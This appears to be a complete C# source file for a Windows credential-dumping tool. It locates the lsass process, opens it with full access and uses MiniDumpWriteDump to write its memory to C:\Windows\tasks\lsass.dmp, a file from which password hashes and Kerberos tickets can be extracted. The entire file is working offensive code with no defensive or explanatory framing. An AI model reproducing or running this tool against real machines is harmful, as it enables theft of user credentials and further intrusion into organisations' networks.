using System;
using System.Diagnostics;
using System.Runtime.InteropServices;
using System.IO;

namespace MiniDump
{
    class Program
    {
        [DllImport("Dbghelp.dll")]
        static extern bool MiniDumpWriteDump(IntPtr hProcess, int ProcessId, 
          IntPtr hFile, int DumpType, IntPtr ExceptionParam, 
          IntPtr UserStreamParam, IntPtr CallbackParam);

        [DllImport("kernel32.dll")]
        static extern IntPtr OpenProcess(uint processAccess, bool bInheritHandle, 
          int processId);
        static string dmpFile = "C:\\Windows\\tasks\\lsass.dmp";
        static void Main(string[] args)
        {
            if (args.Length > 0)
            {
                dmpFile = args[0];                
            }
            if (run())
            {
                Console.WriteLine("Dump successful");
            }
            else
            {
                Console.WriteLine("Dump failed");
            }
        }
        public static bool run()
        {
            FileStream dumpFile = new FileStream(dmpFile, FileMode.Create);
            Process[] lsass = Process.GetProcessesByName("lsass");
            int lsass_pid = lsass[0].Id;

            IntPtr handle = OpenProcess(0x001F0FFF, false, lsass_pid);
            bool dumped = MiniDumpWriteDump(handle, lsass_pid, dumpFile.SafeFileHandle.DangerousGetHandle(), 2, IntPtr.Zero, IntPtr.Zero, IntPtr.Zero);
            dumpFile.Close();
            return dumped;
        }
    }
}